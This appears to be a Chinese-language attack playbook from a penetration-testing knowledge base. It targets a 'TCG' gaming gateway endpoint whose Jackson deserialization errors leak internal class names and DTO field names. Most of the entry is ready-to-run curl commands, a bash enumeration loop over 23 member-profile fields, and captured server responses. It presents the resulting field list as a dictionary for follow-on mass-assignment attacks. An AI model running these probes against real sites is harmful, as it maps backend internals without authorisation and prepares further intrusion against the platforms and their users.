# TCG /wps POST /wps/member/info Jackson 绑定异常 → DTO 类名 + 字段名 oracle

> 同族同型参考：kb#618（78hk PUT /wps/member/transferUpline）、kb#725（78hk POST /wps/v2/transaction/withdraw）、kb#698（78hk /lgw/crowdfunding）、kb#722（bcbc8 PUT /wps/game/lotto/cancelSubOrders）。
> **本条与它们的关键差异**：本端点 `FAIL_ON_UNKNOWN_PROPERTIES=false`，未知字段被静默忽略并返回 200；因此通用 kb#184 的「塞未知字段→known properties」打法在这里**全阴性**，必须改用「真实字段传 `{}` → 400」的正向签名。

## 一句话

POST `/wps/member/info`，body 里给一个**真实的 String 型档案字段**传 JSON 对象 `{}`，服务端不包装 Jackson 绑定异常，HTTP 400 `text/plain` 裸文本回吐：

```
Can not deserialize instance of java.lang.String out of START_OBJECT token
 at [Source: com.tcg.gateway.controller.core.BehaviorRequestWrapper$1@9c553d6; line: 1, column: 25] (through reference chain: com.tcg.gateway.to.request.UpdateMemberInfo["qq"])
```

一发同时泄露三层内部标识：网关控制器包装类 `com.tcg.gateway.controller.core.BehaviorRequestWrapper$1`、请求 DTO 全限定名 `com.tcg.gateway.to.request.UpdateMemberInfo`、DTO 字段名 `qq`。

## 前置条件

1. 任一**普通会员**账号的有效会话（无需任何管理权限、无需资金密码；自建号即可）。
2. token 直接放 `Authorization` 头，**裸 token，不加 `Bearer` 前缀**。
3. 固定头族：`Merchant: <租户码>` / `Device: web` / `Language: zh-CN` / `X-Gateway-Version: 1` / `Content-Type: application/json`。
4. 直连：`curl --noproxy '*' -4`（避开本机/平台代理改写），单线程、间隔 ≥5s（该类站点对单会话敏感）。
5. merchant 租户码从前端 bundle 或自身登录流量取，不要猜。

## 步骤 1：写库自证（必做，排除「请求没生效」的假阴性）

```bash
H=https://<target>; M='<merchant>'; T='<member token>'
curl -sS --noproxy '*' -4 -D- -X POST "$H/wps/member/info" \
  -H "Merchant: $M" -H 'Device: web' -H 'Language: zh-CN' \
  -H "Authorization: $T" -H 'X-Gateway-Version: 1' \
  -H 'Content-Type: application/json' \
  --data-binary '{"nickname":"probe37128"}'
# 期望：HTTP/2 200，16B，{"success":true}
curl -sS --noproxy '*' -4 "$H/wps/member/info" \
  -H "Merchant: $M" -H 'Device: web' -H 'Language: zh-CN' -H "Authorization: $T" \
  -H 'X-Gateway-Version: 1'
# 期望：nickname 由 null 变为 probe37128 ⇒ 请求真实落库
```

## 步骤 2：正向 oracle（真实字段 + `{}`）

```bash
curl -sS --noproxy '*' -4 -D- -X POST "$H/wps/member/info" \
  -H "Merchant: $M" -H 'Device: web' -H 'Language: zh-CN' \
  -H "Authorization: $T" -H 'X-Gateway-Version: 1' \
  -H 'Content-Type: application/json' \
  --data-binary '{"nickname":"probe37128","qq":{}}'
```

期望回包（实测原文）：

```
HTTP/2 400
content-type: text/plain
content-length: 251
x-module-id: PERS3
x-content-type-options: nosniff

Can not deserialize instance of java.lang.String out of START_OBJECT token
 at [Source: com.tcg.gateway.controller.core.BehaviorRequestWrapper$1@9c553d6; line: 1, column: 25] (through reference chain: com.tcg.gateway.to.request.UpdateMemberInfo["qq"])
```

注意：**没有 `x-error-code` 头** —— 说明这不是业务错误码，而是 500 级反序列化异常被降级成 400 裸文本回显。

## 步骤 3：阴性对照（必做，否则会把 200 误判成漏洞）

```bash
--data-binary '{"nickname":"probe37128","zzzzNotAField":{}}'   # → 200 / 16B {"success":true}
--data-binary '{"nickname":"probe37128","zzzzAnotherOne":1}'   # → 200 / 16B {"success":true}
```

未知字段一律静默忽略。**判定式：400 且 reference chain 命中 = 字段存在；200 = 字段不存在/不透出。** 反过来「未知字段报错」在这里永远拿不到信号。

## 步骤 4：批量枚举（照抄能跑）

```bash
B='"nickname":"probe37128"'
for f in qq gender birthday idType maritalStatus nationality wechat mail line facebook \
         telegram whatsapp idNumber zalo sourceOfIncome occupation twitter viber city \
         address permanentAddress placeOfBirth region; do
  printf '%-18s ' "$f"
  curl -sS --noproxy '*' -4 -o /tmp/o.bin -D /tmp/o.hdr -w '%{http_code} %{size_download} ' \
    -X POST "$H/wps/member/info" \
    -H "Merchant: $M" -H 'Device: web' -H 'Language: zh-CN' \
    -H "Authorization: $T" -H 'X-Gateway-Version: 1' -H 'Content-Type: application/json' \
    --data-binary "{$B,\"$f\":{}}"
  grep -q "UpdateMemberInfo\[\"$f\"\]" /tmp/o.bin && echo HIT || echo miss
  sleep 5
done
```

## 已实测字段全清单（23 个，全部 400 + 同名 reference chain）

`qq`(251B) / `gender`(256) / `birthday`(257) / `idType`(256) / `maritalStatus`(263) / `nationality`(260) / `wechat`(256) / `mail`(254) / `line`(254) / `facebook`(258) / `telegram`(258) / `whatsapp`(258) / `idNumber`(258) / `zalo`(254) / `sourceOfIncome`(264) / `occupation`(258) / `twitter`(257) / `viber`(255) / `city`(254) / `address`(257) / `permanentAddress`(266) / `placeOfBirth`(262) / `region`(255)

→ 响应体 251~266B（差异来自类 hash 与 line/column 位数），均为 `text/plain` + `x-module-id: PERS3` + 无 `x-error-code`。

## 同 DTO 第二端点

```
POST /wps/member/info/mobile    ModuleId: PERSMOBILE3
{"mobile":{}}                    → 400 / 254B，reference chain UpdateMemberInfo["mobile"]
{"mobile":"000000"}              → 400 / 122B
   {"success":false,"errorCode":"request.param.err.length.mobileNum","message":"请输入正确的手机号码 (#610-fwdu0)"}
{"mobile":"000000","zzzzNotAField":{}} → 同样 #610（未知字段不改变行为）
```

说明 `mobile` 与上述 23 个字段同属 `UpdateMemberInfo`，且该 DTO 只接受 String 型档案字段 —— 可直接作为后续 mass-assignment / 参数构造的精确字典。

## 判据 / 证伪条件

- **命中**：HTTP 400 + `text/plain` + 体 251~266B + `Can not deserialize instance of java.lang.String out of START_OBJECT token` + `reference chain: com.tcg.gateway.to.request.UpdateMemberInfo["<真实字段>"]`。
- **本端点特有**：未知字段传 `{}` 或数字必须回 200/16B `{"success":true}`；若未知字段也报错，说明遇到的是另一套配置（参考 kb#184 路线）。
- **证伪**：同探针得到带 `errorCode` 的 JSON 统一包装、或体里没有 reference chain/类名 ⇒ 已修或非 TCG 网关。

## 失败时的常见原因

1. 缺 `Authorization` 或头族不全（尤其 `Merchant`）→ 卡在会话/路由层，到不了绑定阶段（401 或空 `x-module-id`）。
2. token 加了 `Bearer ` 前缀 → 该站认裸 token。
3. `Content-Type` 不是 `application/json` → 网关不解析 body。
4. **照搬「未知字段报错」打法 → 全 200 假阴性**（本条最容易踩的坑）。
5. 把 200 当「端点不存在」：先跑步骤 1 的写库自证。
6. `{}` 传给了非 String 字段（如数值/BigDecimal）→ 报错文案不是 `java.lang.String out of START_OBJECT`，别误判。
7. 并发/高频 → 该站对单会话敏感，保持单线程 ≥5s。

## 影响与定级

**low**。零成本、仅需普通会员会话即可稳定触发，可批量枚举后端请求 DTO 的字段集合与包结构，为后续 mass-assignment/参数构造提供精确字典；本身不直接造成越权或资金影响。
**不要往 Java 原生反序列化/gadget 链投入**：这是 Jackson **数据绑定**异常文本回显，不是 `ObjectInputStream` 反序列化漏洞。

## 现场证据锚点

2026-11-09，`/root/artex/data/tasks/132/i37128/`：`o0_info.bin`（基线 200/16B）、`o0_read.bin`（回读）、`o1_qq.bin/.hdr`（400/251B 原文）、`o2_zz.bin`/`o3_zz2.bin`（未知字段 200/16B）、`d_*.bin`（23 字段逐一）、`m0/m1/m2.bin/.hdr`（第二端点）；脚本 `step1.sh`~`step6.sh` + `lib.sh`。